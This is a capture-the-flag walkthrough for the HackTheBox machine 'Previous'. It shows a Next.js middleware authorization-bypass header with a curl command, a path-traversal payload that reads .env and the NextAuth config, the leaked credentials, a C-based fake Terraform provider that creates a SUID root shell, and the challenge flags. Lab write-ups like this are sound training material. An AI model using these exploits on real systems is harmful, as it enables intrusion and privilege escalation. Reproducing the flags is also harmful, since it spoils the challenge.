# PREVIOUS HackTheBox Walkthrough

## Enumeration

### Port Scan
- 22 SSH
- 80 HTTP

### Reconnaissance
- Added `previous.htb` to `/etc/hosts`:
  ```bash
  echo '10.10.11.83 previous.htb' | sudo tee -a /etc/hosts
  ```
- The application runs **Next.js 15.2.2**.
- Found an Authorization Bypass exploit requiring the header:
  ```http
  x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
  ```

## Exploitation

### Bypass Authentication
- Using curl:
  ```bash
  curl -i http://previous.htb/docs -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
  ```
- Bypass successful → Accessed `/docs`.

### Directory Enumeration
- Gobuster results:
  - `/docs` (307)
  - `/api` (307)
  - `/signin` (200)
- Fuzzed `/api` with header → Found `/download`.

### Local File Inclusion (LFI)
- Parameter: `example`
- Example payload:
  ```
  ../../../proc/self/cwd/.env
  ```
- Extracted secret:
  ```
  NEXTAUTH_SECRET=82a464f1c3509a81d5c973c31a23c61a1
  ```

### Extracting Credentials
- Located NextAuth configuration at:
  ```
  ../../../proc/self/cwd/.next/server/pages/api/auth/[...nextauth].js
  ```
- Found credentials:
  ```
  username: jeremy
  password: MyNameIsJeremyAndILovePancakes
  ```

### Gaining Access
- SSH login successful with above credentials.

## Privilege Escalation

### Terraform Exploit
- User `jeremy` can run:
  ```bash
  sudo /usr/bin/terraform -chdir=/opt/examples apply
  ```
- Terraform config points to custom provider path via `.terraformrc`.

### Exploit Steps
1. Create malicious provider:
   ```c
   #include <stdlib.h>
   int main() {
       system("cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash");
       return 0;
   }
   ```
2. Compile and place as fake provider:
   ```bash
   gcc -o /home/jeremy/fakeprov/terraform-provider-examples /tmp/setuid.c
   chmod +x /home/jeremy/fakeprov/terraform-provider-examples
   ```
3. Update `.terraformrc` to use fake provider.
4. Run terraform again → Generates `/tmp/rootbash` with SUID.

### Root Access
```bash
/tmp/rootbash -p
cat /home/jeremy/user.txt   # 6548445d13198c73d1d7c9e947dd5bba
cat /root/root.txt          # ca742d65b0aaf727b9562a2f27a23c93
```

---
## Flags
- User flag: `6548445d13198c73d1d7c9e947dd5bba`
- Root flag: `ca742d65b0aaf727b9562a2f27a23c93`
